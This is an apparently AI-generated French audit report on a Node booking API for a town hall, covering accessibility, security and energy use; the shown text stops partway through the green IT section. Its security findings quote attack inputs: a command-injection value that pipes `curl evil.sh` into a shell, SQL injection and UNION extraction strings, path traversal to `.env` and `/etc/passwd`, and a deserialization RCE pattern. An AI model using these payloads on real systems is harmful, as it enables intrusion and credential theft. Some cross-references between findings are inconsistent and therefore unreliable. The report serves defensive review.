# Rapport d'audit — `api-node`

> **Note globale : D** (49/100) · accessibilité · sécurité · green IT

| | |
|---|---|
| Dépôt | `https://github.com/RoxaneGall/audit-02-api-node` @ `1f7f724` |
| Périmètre | 19 fichiers, 0.0 Mo |
| Technologies | html, javascript, node (express) |
| Généré le | 04/12/2026 10:00 par un workflow agentique (pré-scan + 3 agents Claude Code `sonnet`) |

## Synthèse

| Axe | Score | 🔴 Critique | 🟠 Majeure | 🟡 Mineure |
|---|---|---|---|---|
| ♿ Accessibilité | 78/100 | 0 | 3 | 4 |
| 🔒 Sécurité | 2/100 | 7 | 8 | 3 |
| 🌱 Green IT | 66/100 | 1 | 6 | 5 |
| **Total** | **49/100** | **8** | **17** | **12** |

- ♿ **Accessibilité** : Le dépôt est une API Node sans interface web ; le seul artefact d'interface est le gabarit d'e-mail src/templates/confirmation.html (envoyé par src/utils/mail.js). Il cumule plusieurs défauts d'accessibilité : logo sans alt, lang absent, pied de page à contraste très faible (~1,9:1), statut transmis par la seule couleur, lien générique.
- 🔒 **Sécurité** : L'API est gravement vulnérable : exécution de code à distance sans authentification (désérialisation du cookie prefs), injections SQL et commande, path traversal, JWT jamais vérifié (n'importe qui peut se faire passer pour admin) et secrets de production commités. Les dépendances sont pour la plupart anciennes avec des CVE connues. L'état est très éloigné d'un niveau déployable.
- 🌱 **Green IT** : Petite API Node sans assets lourds, mais avec un job de rappel qui interroge toute la table des réservations toutes les 10 s (N+1 SQL), un N+1 sur la liste des salles, et plusieurs pratiques coûteuses (bodies 50 Mo, nodemon et image node:latest en prod, SELECT *, moment/lodash pour un usage trivial). Les gains les plus importants viennent du job de rappel et de l'absence de pagination/cache.

## Plan d'action prioritaire

| # | Axe | Problème | Sévérité | Emplacements |
|---|---|---|---|---|
| 1 | 🔒 | [Désérialisation non sûre du cookie `prefs` (RCE sans authentification)](#sec-01) | 🔴 critique | 3 |
| 2 | 🌱 | [Job de rappel : polling toutes les 10 s, scan complet + N+1 SQL](#green-01) | 🔴 critique | 3 |
| 3 | 🔒 | [JWT décodé mais jamais vérifié : usurpation d'identité et élévation admin](#sec-02) | 🔴 critique | 2 |
| 4 | 🔒 | [Injection de commande shell dans l'export zip](#sec-03) | 🔴 critique | 2 |
| 5 | 🔒 | [Path traversal en lecture et écriture dans /api/export](#sec-04) | 🔴 critique | 2 |
| 6 | 🔒 | [Secrets de production commités (.env) et valeurs par défaut en dur](#sec-05) | 🔴 critique | 2 |
| 7 | 🔒 | [Injection SQL dans le login (contournement d'authentification)](#sec-06) | 🔴 critique | 1 |
| 8 | 🔒 | [Injection SQL dans la recherche de salles](#sec-07) | 🔴 critique | 1 |
| 9 | 🌱 | [Export : SELECT * complet, CSV construit en mémoire, écriture synchrone et fork de processus zip](#green-02) | 🟠 majeure | 4 |
| 10 | 🔒 | [IDOR et mass assignment sur les réservations](#sec-08) | 🟠 majeure | 3 |

## ♿ Accessibilité

**Score : 78/100** — Le dépôt est une API Node sans interface web ; le seul artefact d'interface est le gabarit d'e-mail src/templates/confirmation.html (envoyé par src/utils/mail.js). Il cumule plusieurs défauts d'accessibilité : logo sans alt, lang absent, pied de page à contraste très faible (~1,9:1), statut transmis par la seule couleur, lien générique.

| ID | Sévérité | Problème | Emplacement |
|---|---|---|---|
| [A11Y-01](#a11y-01) | 🟠 majeure | Contraste insuffisant du pied de page de l'e-mail | `src/templates/confirmation.html`:25 |
| [A11Y-02](#a11y-02) | 🟠 majeure | Logo sans attribut alt | `src/templates/confirmation.html`:10 |
| [A11Y-03](#a11y-03) | 🟠 majeure | Attribut lang absent sur <html> | `src/templates/confirmation.html`:2 |
| [A11Y-04](#a11y-04) | 🟡 mineure | Tableau de mise en page sans rôle présentation, sans landmark ni structure de titres | `src/templates/confirmation.html`:7, `src/templates/confirmation.html`:15 |
| [A11Y-05](#a11y-05) | 🟡 mineure | Statut de la demande transmis uniquement par la couleur | `src/templates/confirmation.html`:18 |
| [A11Y-06](#a11y-06) | 🟡 mineure | Lien à l'intitulé générique « cliquez ici » | `src/templates/confirmation.html`:21 |
| [A11Y-07](#a11y-07) | 🟡 mineure | Page sans <title> | `src/templates/confirmation.html`:3 |

<a id="a11y-01"></a>
### A11Y-01 — Contraste insuffisant du pied de page de l'e-mail

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/templates/confirmation.html`:25
- **Référence** : WCAG 1.4.3 / RGAA 3.2
- **Impact** : Texte #bbbbbb sur #ffffff : ratio estimé ≈ 1,9:1, très inférieur au seuil de 4,5:1 ; en plus la taille de 10px le rend quasi illisible pour les personnes malvoyantes.

```
<td style="padding:16px 24px;color:#bbbbbb;font-size:10px;">Mairie de Villebrune · Services techniques · Ne pas répondre à ce message.</td> (fond #ffffff)
```

**Correction** : Utiliser une couleur plus foncée (ex. #595959, ratio ≈ 7:1) et une taille ≥ 12-13px : color:#595959;font-size:12px;

<a id="a11y-02"></a>
### A11Y-02 — Logo sans attribut alt

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/templates/confirmation.html`:10
- **Référence** : WCAG 1.1.1 / RGAA 1.1
- **Impact** : Le lecteur d'écran annonce le nom de fichier ou rien ; l'identité de l'expéditeur (Mairie) n'est pas transmise. Sans images chargées (courant dans les clients mail), aucun texte de remplacement.

```
<img src="https://reservsalles.villebrune.example/img/logo-mairie.png" width="180">
```

**Correction** : <img src="..." width="180" alt="Mairie de Villebrune">

<a id="a11y-03"></a>
### A11Y-03 — Attribut lang absent sur <html>

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/templates/confirmation.html`:2
- **Référence** : WCAG 3.1.1 / RGAA 8.3
- **Impact** : Les lecteurs d'écran ne savent pas quelle langue de synthèse vocale utiliser ; le contenu français peut être lu avec une mauvaise prononciation.

```
<html>
```

**Correction** : <html lang="fr">

<a id="a11y-04"></a>
### A11Y-04 — Tableau de mise en page sans rôle présentation, sans landmark ni structure de titres

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/templates/confirmation.html`:7, `src/templates/confirmation.html`:15
- **Référence** : WCAG 1.3.1, 1.4.10 / RGAA 5.4, 9.1, 12.6
- **Impact** : Le tableau est un tableau de mise en page : sans role="presentation" il est annoncé comme tableau de données (sans en-têtes). Le titre n'est pas un vrai titre (<h1>) et aucun landmark principal n'existe, ce qui complique la navigation. width="600" fixe gêne aussi le zoom/reflow sur mobile.

```
<table width="600" ...> sans <th>/role ; titre en <p style="font-size:20px;font-weight:bold;">Réservation n°{{numero}}</p> ; pas de <main>
```

**Correction** : <table role="presentation" width="100%" style="max-width:600px"> ; remplacer le <p> du titre par <h1 style="font-size:20px;margin:0">Réservation n°{{numero}}</h1> ; envelopper le contenu principal dans <main> (ou role="main").

<a id="a11y-05"></a>
### A11Y-05 — Statut de la demande transmis uniquement par la couleur

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/templates/confirmation.html`:18
- **Référence** : WCAG 1.4.1, 1.4.11 / RGAA 3.1
- **Impact** : Une pastille orange vide indique l'état « en attente » ; le libellé ne dit pas le statut lui-même. Information inaccessible aux personnes daltoniennes et aux lecteurs d'écran. Le carré orange (#f39c12 sur blanc ≈ 2,3:1) est aussi sous le seuil de 3:1 des éléments graphiques.

```
<span style="display:inline-block;width:12px;height:12px;background:#f39c12;"></span> Statut de la demande
```

**Correction** : Écrire le statut en texte : « Statut de la demande : en attente de validation » et supprimer ou rendre décorative la pastille (aria-hidden / contraste suffisant).

<a id="a11y-06"></a>
### A11Y-06 — Lien à l'intitulé générique « cliquez ici »

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/templates/confirmation.html`:21
- **Référence** : WCAG 2.4.4 / RGAA 6.1
- **Impact** : Hors contexte (liste de liens du lecteur d'écran), l'intitulé n'indique pas la destination.

```
<a href="https://reservsalles.villebrune.example/mes-reservations">cliquez ici</a>
```

**Correction** : <a href="...">suivre ou annuler votre demande de réservation</a>

<a id="a11y-07"></a>
### A11Y-07 — Page sans <title>

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/templates/confirmation.html`:3
- **Référence** : WCAG 2.4.2 / RGAA 8.5
- **Impact** : Le document n'a pas de titre ; certains clients mail ou la vue « afficher dans le navigateur » n'ont pas de nom de page.

```
<head><meta charset="utf-8"></head>
```

**Correction** : <title>Confirmation de votre demande de réservation n°{{numero}}</title>

<details><summary>3 faux positifs du pré-scan écartés par l'agent</summary>

- `src/templates/confirmation.html` (table-no-th) : Ce n'est pas un tableau de données : intégré au constat A11Y-07 (table de mise en page à marquer role=presentation), pas un constat séparé.
- `src/templates/confirmation.html` (no-main-landmark) : Regroupé dans A11Y-07.
- `src/templates/confirmation.html` (img-no-alt / html-no-lang / generic-link-text / no-title) : Confirmés (A11Y-02, A11Y-03, A11Y-05, A11Y-06).

</details>

## 🔒 Sécurité

**Score : 2/100** — L'API est gravement vulnérable : exécution de code à distance sans authentification (désérialisation du cookie prefs), injections SQL et commande, path traversal, JWT jamais vérifié (n'importe qui peut se faire passer pour admin) et secrets de production commités. Les dépendances sont pour la plupart anciennes avec des CVE connues. L'état est très éloigné d'un niveau déployable.

| ID | Sévérité | Problème | Emplacement |
|---|---|---|---|
| [SEC-01](#sec-01) | 🔴 critique | Désérialisation non sûre du cookie `prefs` (RCE sans authentification) | `src/utils/preferences.js`:8, `src/server.js`:26, … (+1) |
| [SEC-02](#sec-02) | 🔴 critique | JWT décodé mais jamais vérifié : usurpation d'identité et élévation admin | `src/middleware/authentification.js`:8, `src/routes/auth.js`:38 |
| [SEC-03](#sec-03) | 🔴 critique | Injection de commande shell dans l'export zip | `src/routes/export.js`:15, `src/routes/export.js`:24 |
| [SEC-04](#sec-04) | 🔴 critique | Path traversal en lecture et écriture dans /api/export | `src/routes/export.js`:23, `src/routes/export.js`:32 |
| [SEC-05](#sec-05) | 🔴 critique | Secrets de production commités (.env) et valeurs par défaut en dur | `src/utils/mail.js`:10, `src/routes/auth.js`:8 |
| [SEC-06](#sec-06) | 🔴 critique | Injection SQL dans le login (contournement d'authentification) | `src/routes/auth.js`:29 |
| [SEC-07](#sec-07) | 🔴 critique | Injection SQL dans la recherche de salles | `src/routes/salles.js`:25 |
| [SEC-08](#sec-08) | 🟠 majeure | IDOR et mass assignment sur les réservations | `src/routes/reservations.js`:11, `src/routes/reservations.js`:40, … (+1) |
| [SEC-09](#sec-09) | 🟠 majeure | Conteneur Docker en root, image `latest`, mode dev et .env copié dans l'image | `Dockerfile`:1, `Dockerfile`:4, … (+1) |
| [SEC-10](#sec-10) | 🟠 majeure | Pas de limitation de débit, énumération de comptes et messages d'erreur détaillés | `src/routes/auth.js`:34, `src/server.js`:41, … (+1) |
| [SEC-11](#sec-11) | 🟠 majeure | Mot de passe en clair écrit dans les logs | `src/utils/mail.js`:20, `src/routes/auth.js`:21 |
| [SEC-12](#sec-12) | 🟠 majeure | Mots de passe hachés en MD5 sans sel | `src/routes/auth.js`:11 |
| [SEC-13](#sec-13) | 🟠 majeure | Listing de répertoire public du dossier d'exports | `src/server.js`:28 |
| [SEC-14](#sec-14) | 🟠 majeure | Dépendances obsolètes avec CVE connues ou abandonnées | `package.json`:12 |
| [SEC-15](#sec-15) | 🟠 majeure | CORS avec origine `*` et credentials | `src/server.js`:21 |
| [SEC-16](#sec-16) | 🟡 mineure | En-têtes de sécurité absents et cookie prefs sans attributs | `src/server.js`:19, `src/utils/preferences.js`:14 |
| [SEC-17](#sec-17) | 🟡 mineure | Pas de lockfile et SMTP sans TLS forcé | `package.json`:11, `src/utils/mail.js`:7 |
| [SEC-18](#sec-18) | 🟡 mineure | Jeton de réinitialisation de mot de passe non stocké ni vérifiable | `src/routes/auth.js`:43 |

<a id="sec-01"></a>
### SEC-01 — Désérialisation non sûre du cookie `prefs` (RCE sans authentification)

- **Sévérité** : 🔴 critique
- **Emplacement(s)** : `src/utils/preferences.js`:8, `src/server.js`:26, `package.json`:20
- **Référence** : OWASP A08 / CWE-502
- **Impact** : Un attaquant anonyme envoie un cookie `prefs` contenant un payload node-serialize avec une IIFE (`_$$ND_FUNC$$_function(){...}()`) et exécute des commandes arbitraires sur le serveur à chaque requête, sur n'importe quelle route.

```
const brut = Buffer.from(req.cookies.prefs, "base64").toString(); req.preferences = serialize.unserialize(brut);  // middleware global app.use(preferences.lire)
```

**Correction** : Supprimer node-serialize (CVE-2017-5941). Stocker les préférences en JSON simple et valider : `const p = JSON.parse(Buffer.from(c,'base64').toString()); req.preferences = { langue: ['fr','en'].includes(p.langue) ? p.langue : 'fr', vue: ['mois','semaine'].includes(p.vue) ? p.vue : 'mois' };` dans un try/catch.

<a id="sec-02"></a>
### SEC-02 — JWT décodé mais jamais vérifié : usurpation d'identité et élévation admin

- **Sévérité** : 🔴 critique
- **Emplacement(s)** : `src/middleware/authentification.js`:8, `src/routes/auth.js`:38
- **Référence** : OWASP A07 / CWE-347
- **Impact** : Un attaquant forge un jeton non signé (`alg:none` ou signature quelconque) avec `{"id":1,"role":"admin"}` et accède à toutes les routes protégées, dont /api/export (lecture de fichiers, exécution de commande).

```
const charge = jwt.decode(jeton); if (!charge) ... req.utilisateur = charge;   // jwt.sign({...}, SECRET) sans expiration
```

**Correction** : Utiliser `jwt.verify(jeton, SECRET, { algorithms: ['HS256'] })` dans un try/catch (401 si échec) et signer avec `{ expiresIn: '2h' }`. Supprimer le secret par défaut et faire échouer le démarrage si JWT_SECRET est absent.

<a id="sec-03"></a>
### SEC-03 — Injection de commande shell dans l'export zip

- **Sévérité** : 🔴 critique
- **Emplacement(s)** : `src/routes/export.js`:15, `src/routes/export.js`:24
- **Référence** : OWASP A03 / CWE-78
- **Impact** : Avec `?nom=x; curl evil.sh|sh #`, l'attaquant exécute des commandes arbitraires sur le serveur (accessible dès que le JWT est forgé, cf. SEC-02).

```
const nom = req.query.nom || "reservations"; ... exec("cd " + DOSSIER + " && zip " + nom + ".zip " + nom + ".csv", ...)
```

**Correction** : Valider `nom` (`/^[A-Za-z0-9_-]{1,64}$/`) et ne pas passer par un shell : `execFile('zip', [nom + '.zip', nom + '.csv'], { cwd: DOSSIER }, cb)` ou une librairie (archiver).

<a id="sec-04"></a>
### SEC-04 — Path traversal en lecture et écriture dans /api/export

- **Sévérité** : 🔴 critique
- **Emplacement(s)** : `src/routes/export.js`:23, `src/routes/export.js`:32
- **Référence** : OWASP A01 / CWE-22
- **Impact** : `GET /api/export/fichier?nom=../.env` ou `../../../etc/passwd` renvoie n'importe quel fichier lisible (JWT_SECRET, mot de passe SMTP, base SQLite) ; `archive?nom=../src/server` permet d'écrire un .csv hors du dossier. Un nom absent fait aussi crasher la requête (readFileSync non protégé).

```
const fichier = path.join(DOSSIER, req.query.nom); const contenu = fs.readFileSync(fichier); res.send(contenu);  // et fs.writeFileSync(path.join(DOSSIER, nom + ".csv"), csv)
```

**Correction** : const f = path.resolve(DOSSIER, path.basename(String(req.query.nom))); if (!f.startsWith(DOSSIER + path.sep)) return res.status(400).end(); puis utiliser res.sendFile(f) avec gestion d'erreur ; appliquer la même validation à `nom` dans /archive.

<a id="sec-05"></a>
### SEC-05 — Secrets de production commités (.env) et valeurs par défaut en dur

- **Sévérité** : 🔴 critique
- **Emplacement(s)** : `src/utils/mail.js`:10, `src/routes/auth.js`:8
- **Référence** : OWASP A02 / CWE-798, CWE-540
- **Impact** : Quiconque accède au dépôt obtient le secret de signature JWT (forge de jetons admin) et le mot de passe SMTP de la mairie (envoi de mails de phishing depuis le domaine officiel). Les valeurs restent dans l'historique git.

```
JWT_SECRET=vB9!****** ; SMTP_PASSWORD=Mairie-****** (fichier .env versionné, absent de .gitignore) ; mail.js: pass: process.env.SMTP_PASSWORD || "Mairie-******" ; auth.js: SECRET = ... || "reservsalles-secret"
```

**Correction** : `git rm --cached .env`, ajouter `.env` à .gitignore, révoquer et régénérer JWT_SECRET et le mot de passe SMTP, purger l'historique (git filter-repo), supprimer les valeurs de repli en dur (échec au démarrage si variable absente), fournir uniquement .env.example avec des placeholders.

<a id="sec-06"></a>
### SEC-06 — Injection SQL dans le login (contournement d'authentification)

- **Sévérité** : 🔴 critique
- **Emplacement(s)** : `src/routes/auth.js`:29
- **Référence** : OWASP A03 / CWE-89
- **Impact** : Avec email `admin@x' --` (ou `' OR 1=1 --`), un attaquant se connecte sans mot de passe en tant que n'importe quel utilisateur, y compris admin, et peut extraire toute la base via UNION.

```
const sql = "SELECT * FROM utilisateurs WHERE email = '" + email + "' AND mot_de_passe = '" + hacher(motDePasse) + "'";
```

**Correction** : db.get("SELECT * FROM utilisateurs WHERE email = ? AND mot_de_passe = ?", [email, hacher(motDePasse)], cb) — idéalement récupérer par email puis comparer avec bcrypt/argon2.

<a id="sec-07"></a>
### SEC-07 — Injection SQL dans la recherche de salles

- **Sévérité** : 🔴 critique
- **Emplacement(s)** : `src/routes/salles.js`:25
- **Référence** : OWASP A03 / CWE-89
- **Impact** : Route sans authentification : `?q=' UNION SELECT id,email,mot_de_passe,role,telephone FROM utilisateurs--` exfiltre les e-mails et hachages MD5 de tous les comptes.

```
db.all("SELECT * FROM salles WHERE nom LIKE '%" + q + "%'", ...)  // q = req.query.q, route publique
```

**Correction** : db.all("SELECT * FROM salles WHERE nom LIKE ?", ['%' + q + '%'], cb)

<a id="sec-08"></a>
### SEC-08 — IDOR et mass assignment sur les réservations

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/routes/reservations.js`:11, `src/routes/reservations.js`:40, `src/routes/reservations.js`:53
- **Référence** : OWASP A01 / CWE-639, CWE-915
- **Impact** : Tout utilisateur connecté lit, modifie ou supprime les réservations d'autres associations, et peut s'auto-valider (`statut:"validee"`), mettre `tarif:0` ou réassigner `utilisateur_id`.

```
const maj = Object.assign(resa, req.body);  // UPDATE ... statut = ?, tarif = ?, utilisateur_id = ? ; GET/PUT/DELETE par :id sans test de propriétaire
```

**Correction** : Filtrer par propriétaire (`WHERE id = ? AND utilisateur_id = ?` sauf admin), n'accepter en PUT que salle_id/debut/fin/motif (liste blanche) et réserver statut/tarif à l'admin ; valider aussi les dates et salle_id en POST.

<a id="sec-09"></a>
### SEC-09 — Conteneur Docker en root, image `latest`, mode dev et .env copié dans l'image

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `Dockerfile`:1, `Dockerfile`:4, `Dockerfile`:8
- **Référence** : OWASP A05 / CWE-250, CIS Docker 4.1
- **Impact** : Une RCE (SEC-01/05) donne root dans le conteneur ; `COPY . .` embarque .env et .git dans l'image ; nodemon et devDependencies tournent en production ; tag flottant non reproductible.

```
FROM node:latest / COPY . . / RUN npm install / CMD ["npm", "run", "dev"]  (pas de USER, pas de .dockerignore)
```

**Correction** : FROM node:20-alpine@sha256:<digest>; ajouter .dockerignore (.env, .git, node_modules, data); `RUN npm ci --omit=dev`; `USER node`; `CMD ["node","src/server.js"]`.

<a id="sec-10"></a>
### SEC-10 — Pas de limitation de débit, énumération de comptes et messages d'erreur détaillés

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/routes/auth.js`:34, `src/server.js`:41, `src/server.js`:23
- **Référence** : OWASP A04, A05, A07 / CWE-204, CWE-307, CWE-209
- **Impact** : L'attaquant énumère les e-mails valides, force les mots de passe sans limite de tentatives, et récupère la pile d'appels (chemins, requêtes SQL) à chaque erreur ; les corps de 50 Mo facilitent le déni de service.

```
res.status(401).json({ erreur: existe ? "Mot de passe incorrect" : "Aucun compte pour cet e-mail" }); ... res.status(500).json({ erreur: err.message, pile: err.stack }); bodyParser.json({ limit: "50mb" })
```

**Correction** : Message unique « Identifiants invalides », express-rate-limit sur /api/auth, réponse 500 générique (log serveur uniquement), limite de corps à ~100 kb.

<a id="sec-11"></a>
### SEC-11 — Mot de passe en clair écrit dans les logs

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/utils/mail.js`:20, `src/routes/auth.js`:21
- **Référence** : OWASP A09 / CWE-532
- **Impact** : Chaque inscription écrit le mot de passe en clair dans stdout/logs (accessibles à l'exploitation, agrégateurs de logs) ; réutilisation possible sur d'autres services.

```
console.log("Nouveau compte :", JSON.stringify(utilisateur));  // utilisateur contient motDePasse
```

**Correction** : Ne pas transmettre motDePasse à mail.bienvenue et ne logger que l'id : `console.log('Nouveau compte', utilisateur.id)`.

<a id="sec-12"></a>
### SEC-12 — Mots de passe hachés en MD5 sans sel

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/routes/auth.js`:11
- **Référence** : OWASP A02 / CWE-328, CWE-916
- **Impact** : Combiné à SEC-04, les hachages extraits sont cassés instantanément par rainbow tables ; deux utilisateurs au même mot de passe ont le même hachage.

```
return crypto.createHash("md5").update(motDePasse).digest("hex");
```

**Correction** : Utiliser bcrypt/argon2 : `await bcrypt.hash(mdp, 12)` puis `bcrypt.compare`. Migrer les comptes existants au prochain login.

<a id="sec-13"></a>
### SEC-13 — Listing de répertoire public du dossier d'exports

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/server.js`:28
- **Référence** : OWASP A01 / CWE-548
- **Impact** : Sans aucune authentification, `GET /exports/` liste et permet de télécharger les CSV/ZIP contenant toutes les réservations (identifiants utilisateurs, motifs), contournant la protection admin de /api/export.

```
app.use("/exports", express.static(...), serveIndex(path.join(__dirname, "../exports")));
```

**Correction** : Supprimer ce montage (serve-index et express.static) et servir les exports uniquement via la route admin authentifiée.

<a id="sec-14"></a>
### SEC-14 — Dépendances obsolètes avec CVE connues ou abandonnées

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `package.json`:12
- **Référence** : OWASP A06 / CWE-1104, CWE-1395
- **Impact** : Surface d'attaque connue exploitable (pollution de prototype via lodash, RCE node-serialize, contournements de vérification JWT) sans exploit sur mesure.

```
express 4.16.0, body-parser 1.18.2, lodash 4.17.11 (prototype pollution CVE-2019-10744, CVE-2020-8203), jsonwebtoken 8.5.0 (CVE-2022-23529/23539/23540/23541), moment 2.24.0 (CVE-2022-24785 path traversal, CVE-2022-31129 ReDoS), nodemailer 6.4.2 (CVE-2020-7769 injection de commande), node-serialize 0.0.4 (CVE-2017-5941 RCE), request 2.88.0 (abandonné), sqlite3 4.0.6, serve-index 1.9.1, nodemon 2.0.2 (en dependencies)
```

**Correction** : Mettre à jour (express ≥4.21, body-parser/express.json intégré, lodash ≥4.17.21, jsonwebtoken ≥9, moment ≥2.29.4 ou dayjs, nodemailer ≥6.9, sqlite3 ≥5), supprimer node-serialize, request et serve-index, passer nodemon en devDependencies, lancer `npm audit` en CI.

<a id="sec-15"></a>
### SEC-15 — CORS avec origine `*` et credentials

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/server.js`:21
- **Référence** : OWASP A05 / CWE-942
- **Impact** : Politique CORS grande ouverte : tout site tiers peut appeler l'API depuis le navigateur d'un utilisateur ; une réflexion d'origine ultérieure rendrait l'API lisible avec les cookies de session.

```
app.use(cors({ origin: "*", credentials: true }));
```

**Correction** : cors({ origin: ['https://reservsalles.villebrune.example'], credentials: true }) avec liste blanche explicite.

<a id="sec-16"></a>
### SEC-16 — En-têtes de sécurité absents et cookie prefs sans attributs

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/server.js`:19, `src/utils/preferences.js`:14
- **Référence** : OWASP A05 / CWE-1004, CWE-693
- **Impact** : Durcissement manquant : sniffing/XSS facilités, empreinte du serveur exposée.

```
Aucun helmet/CSP/HSTS ; res.cookie("prefs", ...) sans httpOnly/secure/sameSite ; X-Powered-By Express actif
```

**Correction** : app.use(require('helmet')()); app.disable('x-powered-by'); res.cookie('prefs', v, { httpOnly: true, secure: true, sameSite: 'lax' }).

<a id="sec-17"></a>
### SEC-17 — Pas de lockfile et SMTP sans TLS forcé

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `package.json`:11, `src/utils/mail.js`:7
- **Référence** : OWASP A06, A02 / CWE-319
- **Impact** : Builds non reproductibles (versions transitives changeantes) ; un downgrade STARTTLS exposerait les identifiants SMTP.

```
Aucun package-lock.json ; nodemailer.createTransport({ host, port: 587, auth }) sans requireTLS
```

**Correction** : Commiter package-lock.json et utiliser `npm ci` ; ajouter `requireTLS: true` au transport.

<a id="sec-18"></a>
### SEC-18 — Jeton de réinitialisation de mot de passe non stocké ni vérifiable

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/routes/auth.js`:43
- **Référence** : OWASP A04 / CWE-640
- **Impact** : Le lien envoyé ne peut pas être validé (aucune route de réinitialisation) et des e-mails sont envoyés à n'importe quelle adresse saisie, permettant du spam depuis le domaine de la mairie.

```
const jeton = crypto.randomBytes(32).toString("hex"); mail.reinitialisation(req.body.email, jeton);  // jamais enregistré ; e-mail envoyé même si le compte n'existe pas
```

**Correction** : Ne l'envoyer que si le compte existe, stocker le hachage du jeton avec une expiration, implémenter la route de confirmation et limiter le débit.

<details><summary>6 faux positifs du pré-scan écartés par l'agent</summary>

- `src/routes/salles.js` (sql-concat) : Ligne 14 : `salle.id` provient de la base (entier AUTOINCREMENT), pas d'une entrée utilisateur ; pas exploitable directement, simple mauvaise pratique (aussi un N+1, hors axe).
- `package.json` (deprecated-dependency) : Fusionné dans SEC-12 (request abandonné fait partie du constat dépendances).
- `Dockerfile` (docker-latest-tag) : Fusionné dans SEC-14.
- `package.json` (no-lockfile) : Fusionné dans SEC-17.
- `src/routes/export.js` (command-injection) : La ligne 4 (require child_process) n'est qu'un import ; le vrai sink est la ligne 24, couvert par SEC-05.
- `src/templates/confirmation.html` (xss) : Le seul champ injecté ({{numero}}) est un identifiant entier issu de lastID ; pas d'entrée utilisateur.

</details>

## 🌱 Green IT

**Score : 66/100** — Petite API Node sans assets lourds, mais avec un job de rappel qui interroge toute la table des réservations toutes les 10 s (N+1 SQL), un N+1 sur la liste des salles, et plusieurs pratiques coûteuses (bodies 50 Mo, nodemon et image node:latest en prod, SELECT *, moment/lodash pour un usage trivial). Les gains les plus importants viennent du job de rappel et de l'absence de pagination/cache.

| ID | Sévérité | Problème | Emplacement |
|---|---|---|---|
| [GREEN-01](#green-01) | 🔴 critique | Job de rappel : polling toutes les 10 s, scan complet + N+1 SQL | `src/jobs/rappels.js`:7, `src/jobs/rappels.js`:10, … (+1) |
| [GREEN-02](#green-02) | 🟠 majeure | Export : SELECT * complet, CSV construit en mémoire, écriture synchrone et fork de processus zip | `src/routes/export.js`:16, `src/routes/export.js`:21, … (+2) |
| [GREEN-03](#green-03) | 🟠 majeure | Image Docker node:latest, devDependencies et nodemon en production, pas de cache de couches | `Dockerfile`:1, `Dockerfile`:5, … (+1) |
| [GREEN-04](#green-04) | 🟠 majeure | lodash importé pour un seul _.sortBy | `src/routes/salles.js`:2, `src/routes/salles.js`:22, … (+1) |
| [GREEN-05](#green-05) | 🟠 majeure | N+1 SQL sur la liste des salles, sans pagination ni cache | `src/routes/salles.js`:9, `src/routes/salles.js`:14 |
| [GREEN-06](#green-06) | 🟠 majeure | Limite de body de 50 Mo, compression HTTP absente | `src/server.js`:23, `src/server.js`:24 |
| [GREEN-07](#green-07) | 🟠 majeure | moment importé en entier pour quelques opérations de date | `src/jobs/rappels.js`:1, `src/routes/reservations.js`:2 |
| [GREEN-08](#green-08) | 🟡 mineure | SELECT * sur des tables entières ou avec colonnes inutiles | `src/jobs/rappels.js`:7, `src/jobs/rappels.js`:10, … (+8) |
| [GREEN-09](#green-09) | 🟡 mineure | Logs verbeux : morgan dev, console.log de données utilisateur, stack trace dans la réponse | `src/server.js`:22, `src/server.js`:41, … (+2) |
| [GREEN-10](#green-10) | 🟡 mineure | Dépendances inutilisées ou superflues | `package.json`:15, `package.json`:19, … (+1) |
| [GREEN-11](#green-11) | 🟡 mineure | Logo d'e-mail distant sans dimensions optimisées ni alt | `src/templates/confirmation.html`:10 |
| [GREEN-12](#green-12) | 🟡 mineure | Fichiers d'export générés dans le dépôt et servis en listing statique | `src/server.js`:28 |

<a id="green-01"></a>
### GREEN-01 — Job de rappel : polling toutes les 10 s, scan complet + N+1 SQL

- **Sévérité** : 🔴 critique
- **Emplacement(s)** : `src/jobs/rappels.js`:7, `src/jobs/rappels.js`:10, `src/jobs/rappels.js`
- **Référence** : RGESN 6.x (traitements) / GreenIT BP 'limiter les requêtes' / CWE-405
- **Impact** : Toutes les 10 s : lecture de la table entière + 1 requête par réservation, y compris celles déjà rappelées ou passées. Soit 8 640 scans complets/jour, et (N+1) requêtes par scan : la charge CPU/IO croît linéairement avec l'historique, pour un événement qui n'arrive qu'une fois par réservation. Les passes peuvent aussi se chevaucher.

```
setInterval(verifier, 10 * 1000); ... db.all("SELECT * FROM reservations" ...) puis resas.forEach(... db.get("SELECT * FROM utilisateurs WHERE id = ?" ...))
```

**Correction** : Filtrer en SQL et joindre : SELECT r.id, r.debut, u.email FROM reservations r JOIN utilisateurs u ON u.id = r.utilisateur_id WHERE r.rappel_envoye = 0 AND r.debut > datetime('now') AND r.debut <= datetime('now','+24 hours'). Espacer l'exécution (ex. toutes les 15 min-1 h, ou node-cron horaire) et ajouter un index sur (rappel_envoye, debut).

<a id="green-02"></a>
### GREEN-02 — Export : SELECT * complet, CSV construit en mémoire, écriture synchrone et fork de processus zip

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/routes/export.js`:16, `src/routes/export.js`:21, `src/routes/export.js`:22, `src/routes/export.js`:30
- **Référence** : RGESN 6.x / GreenIT BP 'limiter la consommation mémoire'
- **Impact** : Charge toute la table en RAM, concatène une chaîne par ligne, bloque l'event loop (writeFileSync/readFileSync) et lance un processus zip externe à chaque export ; les fichiers générés s'accumulent dans exports/ sans purge. Le téléchargement lit le fichier entier en mémoire.

```
db.all("SELECT * FROM reservations" ...); csv = csv + ...; fs.writeFileSync(...); exec("cd ... && zip ..."); fs.readFileSync(fichier)
```

